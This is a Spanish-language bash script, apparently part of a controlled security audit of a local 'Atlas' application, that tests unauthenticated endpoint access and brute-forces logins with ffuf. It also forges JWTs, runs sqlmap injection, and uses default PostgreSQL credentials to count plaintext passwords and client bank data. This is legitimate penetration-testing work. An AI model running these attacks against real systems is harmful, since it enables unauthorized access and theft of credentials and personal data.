#!/usr/bin/env bash
# Fase 3 - Pruebas de aplicacion y explotacion controlada (DENTRO de atlas-kali).
#   docker exec atlas-kali bash /auditoria/scripts/02-explotacion.sh
# Requiere ~/.auditoria/secretos.txt (ver jwt_forja.py). Alcance: solo el entorno local de Atlas. Los datos sensibles se muestran redactados.
set -u
OUT=/auditoria/evidencias/03-explotacion; mkdir -p "$OUT"
API="${ATLAS_API:-${ATLAS_SCHEME:-http}://atlas-backend:4000}"
WORK="$HOME/.auditoria"; mkdir -p "$WORK" && chmod 700 "$WORK"   # privado, no /tmp
ts() { date '+%H:%M:%S'; }

echo "[$(ts)] 1. Acceso sin autenticacion a endpoints sensibles (confirma DEF-SEC-01..04)"
{
  printf "%-40s %s\n" "ENDPOINT (sin token)" "HTTP / bytes"
  for ep in /auditoria /usuarios/1 /empresas /roles /empresa-usuarios /contratos/1/file /metricas /docs/; do
    r=$(curl -s -o "$WORK/r" -w "%{http_code}" "$API$ep"); printf "%-40s %s / %s\n" "GET $ep" "$r" "$(wc -c <"$WORK/r")"
  done
} | tee "$OUT/01-acceso-sin-token.txt"

echo "[$(ts)] 2. Fuerza bruta del login con ffuf (sin bloqueo ni CAPTCHA)"
printf "123456\npassword\natlas\nqwerty\nadmin\nadmin123\neditor\n" > "$WORK/claves.txt"
for u in admin editor; do
  ffuf -s -u $API/autenticacion/login -X POST -H 'Content-Type: application/json' \
    -d "{\"nombre_usuario\":\"$u\",\"password\":\"FUZZ\"}" -w "$WORK/claves.txt" -t 4 -mc 200 -timeout 30 \
    -of json -o "$OUT/02-ffuf-login-$u.json" > /dev/null 2>&1
  python3 -c "import json;r=json.load(open('$OUT/02-ffuf-login-$u.json'))['results'];print('$u: '+(f'CLAVE ENCONTRADA tras {len(open(\""$WORK/claves.txt"\").read().split())} intentos sin bloqueo -> '+r[0]['input']['FUZZ'][0]+'***' if r else 'no encontrada'))"
done | tee "$OUT/02-fuerza-bruta-login.txt"

echo "[$(ts)] 3. Forja de JWT con secretos publicos"
python3 /auditoria/scripts/jwt_forja.py | tee "$OUT/03-jwt-forja.txt"

TOKEN=$(curl -s -X POST $API/autenticacion/login -H 'Content-Type: application/json' \
  -d '{"nombre_usuario":"admin","password":"admin"}' | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))')

echo "[$(ts)] 4. Inyeccion SQL con sqlmap (login y busqueda de clientes)"
sqlmap -u "$API/autenticacion/login" --data '{"nombre_usuario":"admin*","password":"x"}' \
  --headers 'Content-Type: application/json' --batch --level 1 --risk 1 --technique BEU \
  --ignore-code 401 --flush-session --timeout 30 --output-dir "$OUT/sqlmap" > "$OUT/04-sqlmap-login.log" 2>&1
sqlmap -u "$API/clientes/search?name=a*" --headers "Authorization: Bearer $TOKEN" --batch --level 2 --risk 1 \
  --technique BEUS --ignore-code 401 --flush-session --timeout 30 --output-dir "$OUT/sqlmap" > "$OUT/05-sqlmap-busqueda.log" 2>&1
grep -hE "is vulnerable|not injectable|do not appear to be injectable|all tested parameters" "$OUT"/0[45]-sqlmap-*.log | sort -u

echo "[$(ts)] 5. Encadenamiento: credenciales por defecto de PostgreSQL -> acceso total a los datos"
export PGPASSWORD=postgres
{
  echo "-- Conexion como postgres/postgres a atlas-postgres:5432 (credencial por defecto hallada con hydra)"
  psql -h atlas-postgres -U postgres -d atlas -At -c "select 'usuarios: '||count(*) from usuarios"
  psql -h atlas-postgres -U postgres -d atlas -At -c "select 'contrasenas en texto plano (no bcrypt): '||count(*) from usuarios where contrasena_hash !~ '^\\\$2[aby]\\\$'"
  echo "-- Muestra redactada (usuario / primera letra de la contrasena / largo):"
  psql -h atlas-postgres -U postgres -d atlas -At -F ' | ' -c "select nombre_usuario, left(contrasena_hash,1)||'***', length(contrasena_hash) from usuarios order by id limit 5"
  psql -h atlas-postgres -U postgres -d atlas -At -c "select 'clientes con RUT: '||count(*) filter (where rut is not null)||' · con cuenta bancaria: '||count(*) filter (where numero_cuenta is not null) from clientes"
  psql -h atlas-postgres -U postgres -d atlas -At -c "select 'documentos PDF de contratos accesibles: '||count(*) from documentos_contrato"
  psql -h atlas-postgres -U postgres -d atlas -At -c "select 'privilegios: superusuario='||rolsuper from pg_roles where rolname='postgres'"
} | tee "$OUT/06-postgres-cadena.txt"

echo "[$(ts)] 6. Cabeceras de seguridad y CORS desde un origen malicioso"
curl -s -D - -o /dev/null -H "Origin: https://sitio-malicioso.example" $API/ | tee "$OUT/07-cabeceras-cors.txt"

echo "[$(ts)] Fin de la explotacion"
